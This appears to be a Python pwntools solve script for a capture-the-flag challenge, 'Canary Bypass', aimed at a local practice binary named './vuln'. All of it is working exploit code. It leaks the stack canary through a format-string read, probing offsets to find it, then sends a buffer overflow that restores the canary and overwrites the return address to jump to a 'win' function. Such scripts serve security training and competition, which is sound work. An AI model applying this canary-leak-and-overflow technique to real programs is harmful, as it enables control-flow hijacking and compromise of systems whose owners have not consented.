#!/usr/bin/env python3
"""
solve.py — Challenge 07: Canary Bypass
Phase 1: Leak canary via format string (%N$p)
Phase 2: Overflow buffer, preserve canary, overwrite RIP
"""

from pwn import *

BINARY = './vuln'
elf    = ELF(BINARY, checksec=False)
context.binary    = elf
context.log_level = 'info'

WIN    = elf.sym['win']

# ── Find canary stack offset ───────────────────────────────────────────────
# Stack layout (from RSP):
#   [buf: 64 bytes][canary: 8 bytes][saved RBP: 8 bytes][RIP]
# Format string arg offset for canary: typically around %7$p–%15$p
# Canary always ends in \x00 byte.
# Find it: send %1$p.%2$p.%3$p... and look for value ending in 00

CANARY_FMT_OFFSET = 11   # adjust per binary (use probe loop)

def find_canary_offset(binary: str = BINARY) -> int:
    for i in range(1, 30):
        p = process(binary)
        p.sendafter(b'Format: ', b'%' + str(i).encode() + b'$p\n')
        out = p.recvline()
        p.close()
        if b'0x' in out:
            val_str = out.strip().split(b'0x')[-1]
            try:
                val = int(val_str, 16)
                if (val & 0xff) == 0 and val > 0x10000:
                    log.success(f"Canary likely at offset %{i}$p: {hex(val)}")
                    return i
            except Exception:
                pass
    return CANARY_FMT_OFFSET


def exploit():
    p = process(BINARY)

    # ── Phase 1: Leak canary ─────────────────────────────────────────────
    fmt_payload = b'%' + str(CANARY_FMT_OFFSET).encode() + b'$p\n'
    p.sendafter(b'Format: ', fmt_payload)

    line = p.recvline().strip()
    canary = int(line, 16)
    log.success(f"Canary: {hex(canary)}")
    assert (canary & 0xff) == 0, "Canary should end in 0x00!"

    # ── Phase 2: Overflow, preserve canary, overwrite RIP ───────────────
    # Stack frame layout in vuln():
    #   [buf: 64][canary: 8][saved RBP: 8][RIP]
    OFFSET     = 64
    CANARY_OFF = 64       # canary right after buf
    RBP_OFF    = 72
    RIP_OFF    = 80

    payload  = b'A' * OFFSET           # fill buf
    payload += p64(canary)             # restore canary ← crucial
    payload += p64(0)                  # saved RBP (junk)
    payload += p64(WIN)                # overwrite RIP with win()

    p.sendafter(b'Overflow: ', payload)
    p.recvall(timeout=2)

if __name__ == '__main__':
    exploit()
